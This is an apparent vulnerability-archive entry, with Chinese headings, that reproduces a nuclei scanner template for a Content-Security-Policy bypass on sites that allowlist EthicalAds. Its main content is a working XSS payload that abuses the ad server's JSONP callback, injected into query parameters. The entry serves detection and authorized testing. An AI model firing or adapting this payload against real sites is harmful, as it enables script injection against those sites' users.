---
title: 'ethicalads-server-csp-bypass: Content-Security-Policy Bypass - EthicalAds Server'
cve: ''
severity: 中危
type: ''
vendor: ''
product: EthicalAds Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ethicalads-server-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/WJukThMx0cPxPKU1snKrOSnI4keFBiyZKimR_HfaZ7ADm33Zi1aYjvMaJ9tGyhSAeKZ7Ej_L0qowRTFRRIw-rEEc77HHNjj0p7xfu92Qku8bwsfiexgNjhJCMz2Wmg
references:
- https://github.com/readthedocs/ethical-ad-server
- https://github.com/readthedocs/ethicalads.io
- https://www.ethicalads.io/
- https://github.com/readthedocs/ethical-ad-client/issues/228
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
---

# ethicalads-server-csp-bypass: Content-Security-Policy Bypass - EthicalAds Server

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WJukThMx0cPxPKU1snKrOSnI4keFBiyZKimR_HfaZ7ADm33Zi1aYjvMaJ9tGyhSAeKZ7Ej_L0qowRTFRRIw-rEEc77HHNjj0p7xfu92Qku8bwsfiexgNjhJCMz2Wmg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：EthicalAds Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: ethicalads-server-csp-bypass

info:
  name: Content-Security-Policy Bypass - EthicalAds Server
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,ethicalads-server,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "ethicalads.io"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: ethicalads_server_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://server.ethicalads.io/api/v1/decision/?publisher=jsbin&ad_types=x&format=jsonp&div_ids=x&callback=alert(1)-"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "ethicalads_server_csp_xss == true"
# digest: 4a0a004730450220546d4f29eb6ac95ad413645b5cbb5ea987a55d3b4cad196178a99827b8bcdfea022100c91190c99c97cc22e60f9a74bf56c5e8d420c9393332d4cc4ce90ba20260ecd1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ethicalads-server-csp-bypass-content-security-policy-bypass-ethicalads-server.yaml`](../../pocs/2025/2025_ethicalads-server-csp-bypass-content-security-policy-bypass-ethicalads-server.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ethicalads-server-csp-bypass.yaml
- https://github.com/readthedocs/ethical-ad-server
- https://github.com/readthedocs/ethicalads.io
- https://www.ethicalads.io/
- https://github.com/readthedocs/ethical-ad-client/issues/228
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
